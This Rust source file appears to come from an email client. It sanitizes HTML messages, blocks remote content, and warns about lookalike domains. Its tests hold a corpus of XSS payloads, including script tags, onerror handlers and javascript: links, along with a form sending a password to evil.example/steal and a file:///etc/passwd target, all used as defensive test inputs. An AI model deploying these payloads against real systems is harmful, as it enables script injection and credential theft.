//! Turning a message body into a page that is safe to show: sanitized HTML, links
//! routed through the shell, remote content blocked unless the sender is trusted.
//! The page is served under [`csp`] into an iframe with `sandbox=""`.

use std::borrow::Cow;
use std::collections::HashSet;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

use url::Url;

/// The scheme the app serves rendered messages and link clicks under.
pub const MESSAGE_SCHEME: &str = "stillpost-message";

/// How the webview spells the scheme's origin: Windows and Android serve custom
/// schemes over `http://<scheme>.localhost`.
pub fn message_origin() -> String {
    if cfg!(any(windows, target_os = "android")) {
        format!("http://{MESSAGE_SCHEME}.localhost")
    } else {
        format!("{MESSAGE_SCHEME}://localhost")
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Rendered {
    pub html: String,
    /// The message wanted remote images and did not get them.
    pub remote_blocked: bool,
    pub remote_allowed: bool,
}

/// The policy for a rendered message: inline styles and embedded images only, plus
/// HTTPS images when the sender is trusted. No scripts, fonts, frames or forms.
pub fn csp(remote_allowed: bool) -> String {
    let images = if remote_allowed {
        "data: https:"
    } else {
        "data:"
    };
    format!(
        "default-src 'none'; style-src 'unsafe-inline'; img-src {images}; \
         base-uri 'none'; form-action 'none'"
    )
}

/// The page for a body: its HTML if it has any, else its text.
pub fn message(html: Option<&str>, text: Option<&str>, remote_allowed: bool) -> Rendered {
    let blocked = Arc::new(AtomicBool::new(false));
    let content = match (html, text) {
        (Some(html), _) => sanitize(html, remote_allowed, &blocked),
        (None, Some(text)) => format!(
            "<pre style=\"white-space: pre-wrap; font: inherit\">{}</pre>",
            ammonia::clean_text(text)
        ),
        (None, None) => String::new(),
    };
    Rendered {
        html: format!(
            "<!doctype html><html><head><meta charset=\"utf-8\"><style>{BASE_STYLE}</style>\
             </head><body>{content}</body></html>"
        ),
        remote_blocked: blocked.load(Ordering::Relaxed),
        remote_allowed,
    }
}

const BASE_STYLE: &str = "body{margin:16px;font:14px/1.5 system-ui,sans-serif;\
                          color:#1b1b1a;background:#fff;overflow-wrap:anywhere}\
                          img{max-width:100%;height:auto}";

fn sanitize(html: &str, remote_allowed: bool, blocked: &Arc<AtomicBool>) -> String {
    let origin = message_origin();
    let blocked = Arc::clone(blocked);
    ammonia::Builder::default()
        .add_tags(["font", "center", "style"])
        .rm_clean_content_tags(["style"])
        .add_generic_attributes([
            "style",
            "class",
            "align",
            "valign",
            "width",
            "height",
            "bgcolor",
            "border",
            "cellpadding",
            "cellspacing",
            "color",
            "face",
            "size",
            "dir",
        ])
        .url_schemes(HashSet::from(["http", "https", "mailto", "data"]))
        .url_relative(ammonia::UrlRelative::Deny)
        .link_rel(Some("noopener noreferrer"))
        .attribute_filter(move |element, attribute, value| {
            match (element, attribute) {
                ("a", "href") => link(&origin, value).map(Cow::Owned),
                ("img", "src") => image(value, remote_allowed, &blocked),
                // Remote sources hide in more places than `img src`; drop them all.
                (_, "srcset" | "background" | "poster" | "longdesc" | "cite" | "action") => None,
                _ => Some(Cow::Borrowed(value)),
            }
        })
        .clean(html)
        .to_string()
}

/// Routes a link through the shell, which shows its real target before opening it.
fn link(origin: &str, href: &str) -> Option<String> {
    let url = Url::parse(href).ok()?;
    matches!(url.scheme(), "http" | "https" | "mailto").then(|| {
        let to: String = url::form_urlencoded::byte_serialize(url.as_str().as_bytes()).collect();
        format!("{origin}/link?to={to}")
    })
}

fn image<'v>(src: &'v str, remote_allowed: bool, blocked: &AtomicBool) -> Option<Cow<'v, str>> {
    let scheme = Url::parse(src).ok()?.scheme().to_owned();
    match scheme.as_str() {
        "data" if src.starts_with("data:image/") => Some(Cow::Borrowed(src)),
        "https" if remote_allowed => Some(Cow::Borrowed(src)),
        "http" | "https" => {
            blocked.store(true, Ordering::Relaxed);
            None
        }
        _ => None,
    }
}

/// A link the shell may open, with what to warn about before it does.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct Link {
    pub url: String,
    pub warning: Option<String>,
}

/// The target of a click on a rendered link, from the query of its `/link` URL.
pub fn clicked(query: &str) -> Option<Link> {
    let (_, to) = url::form_urlencoded::parse(query.as_bytes()).find(|(key, _)| key == "to")?;
    openable(&to)
}

/// `url` if it is a web or mail address, the only kinds the shell hands to the OS.
pub fn openable(url: &str) -> Option<Link> {
    let url = Url::parse(url).ok()?;
    matches!(url.scheme(), "http" | "https" | "mailto").then(|| Link {
        warning: link_warning(&url),
        url: url.into(),
    })
}

/// An internationalised domain, whose letters may imitate another (`xn--` labels, RFC 3492).
fn link_warning(target: &Url) -> Option<String> {
    let host = target.host_str()?;
    host.split('.')
        .any(|label| label.starts_with("xn--"))
        .then(|| {
            format!(
                "{host} uses international letters, which can imitate another domain. \
                 Check it before you open it."
            )
        })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn page(html: &str) -> Rendered {
        message(Some(html), None, false)
    }

    /// A small corpus of hostile messages: each must render without running code,
    /// submitting anything or loading remote content.
    const HOSTILE: &[&str] = &[
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<body onload=alert(1)>",
        "<a href=\"javascript:alert(1)\">click</a>",
        "<a href=\"JaVaScRiPt:alert(1)\">click</a>",
        "<iframe src=\"https://evil.example\"></iframe>",
        "<object data=\"https://evil.example/x.swf\"></object>",
        "<embed src=\"https://evil.example/x\">",
        "<form action=\"https://evil.example/steal\"><input name=password></form>",
        "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">",
        "<base href=\"https://evil.example/\">",
        "<link rel=stylesheet href=\"https://evil.example/x.css\">",
        "<svg><script>alert(1)</script></svg>",
        "<svg onload=alert(1)></svg>",
        "<math><mtext><img src=x onerror=alert(1)></mtext></math>",
        "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
        "<img src=\"data:text/html;base64,PHNjcmlwdD4=\">",
        "<table background=\"https://evil.example/track.gif\"><tr><td>x</td></tr></table>",
        "<img srcset=\"https://evil.example/track.gif 1x\">",
        "<video poster=\"https://evil.example/p.jpg\"></video>",
        "<div style=\"background:url(https://evil.example/track.gif)\">x</div>",
        "<style>@import url(https://evil.example/x.css); body{background:url(//evil.example/t)}</style>",
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
    ];

    #[test]
    fn hostile_messages_lose_every_way_to_run_code_or_submit() {
        for input in HOSTILE {
            let html = page(input).html.to_lowercase();
            for banned in [
                "<script",
                "onerror",
                "onload",
                "javascript:",
                "<iframe",
                "<object",
                "<embed",
                "<form",
                "<input",
                "<meta http",
                "<base",
                "<link",
                "data:text/html",
            ] {
                assert!(!html.contains(banned), "{input:?} kept {banned:?}: {html}");
            }
        }
    }

    #[test]
    fn remote_content_is_blocked_by_markup_and_by_policy() {
        for input in HOSTILE {
            let html = page(input).html;
            for attribute in ["src=\"https:", "srcset=", "background=\"", "poster="] {
                assert!(
                    !html.contains(attribute),
                    "{input:?} kept {attribute}: {html}"
                );
            }
        }
        // What markup cannot catch (CSS `url()`, `@import`) the policy refuses.
        let policy = csp(false);
        assert!(policy.contains("default-src 'none'"));
        assert!(policy.contains("img-src data:;"));
        assert!(!policy.contains("script-src"));
        assert!(!policy.contains("https:"));
    }

    #[test]
    fn a_tracking_pixel_is_dropped_and_reported() {
        let rendered = page("<p>Hi</p><img src=\"https://t.example/open.gif\" width=1 height=1>");

        assert!(rendered.remote_blocked);
        assert!(!rendered.html.contains("t.example"));
        assert!(rendered.html.contains("<p>Hi</p>"));
    }

    #[test]
    fn trusted_senders_get_their_https_images() {
        let rendered = message(
            Some("<img src=\"https://cdn.example/logo.png\">"),
            None,
            true,
        );

        assert!(!rendered.remote_blocked);
        assert!(rendered.html.contains("https://cdn.example/logo.png"));
        assert!(csp(true).contains("img-src data: https:"));
    }

    #[test]
    fn links_go_through_the_shell() {
        let html = page("<a href=\"https://shop.example/a?b=c\">Shop</a>").html;

        let expected = format!(
            "href=\"{}/link?to=https%3A%2F%2Fshop.example%2Fa%3Fb%3Dc\"",
            message_origin()
        );
        assert!(html.contains(&expected), "{html}");
    }

    #[test]
    fn keeps_mail_layout() {
        let html = page(
            "<style>.x{color:red}</style><table width=\"600\" bgcolor=\"#fff\" \
             cellpadding=\"4\"><tr><td class=\"x\" style=\"padding:8px\" align=\"center\">\
             <font color=\"red\">Hi</font></td></tr></table>",
        )
        .html;

        for kept in [
            ".x{color:red}",
            "width=\"600\"",
            "bgcolor=\"#fff\"",
            "class=\"x\"",
            "style=\"padding:8px\"",
            "<font color=\"red\">",
        ] {
            assert!(html.contains(kept), "lost {kept}: {html}");
        }
    }

    #[test]
    fn shows_plain_text_as_text() {
        let html = message(None, Some("1 < 2 & <b>not bold</b>"), false).html;

        assert!(html.contains("&lt;b&gt;"), "{html}");
        assert!(!html.contains("<b>"), "{html}");
    }

    #[test]
    fn a_click_names_its_target_and_only_web_or_mail_targets_open() {
        let link = clicked("to=https%3A%2F%2Fshop.example%2Fa%3Fb%3Dc").unwrap();

        assert_eq!(link.url, "https://shop.example/a?b=c");
        assert_eq!(link.warning, None);
        assert!(clicked("to=javascript%3Aalert(1)").is_none());
        assert!(clicked("to=file%3A%2F%2F%2Fetc%2Fpasswd").is_none());
        assert!(clicked("other=x").is_none());
        assert!(openable("mailto:jane@example.com").is_some());
    }

    #[test]
    fn warns_about_internationalised_domains() {
        let lookalike = Url::parse("https://xn--pypal-4ve.com/login").unwrap();
        let plain = Url::parse("https://paypal.com/login").unwrap();

        assert!(link_warning(&lookalike).is_some());
        assert!(link_warning(&plain).is_none());
    }
}
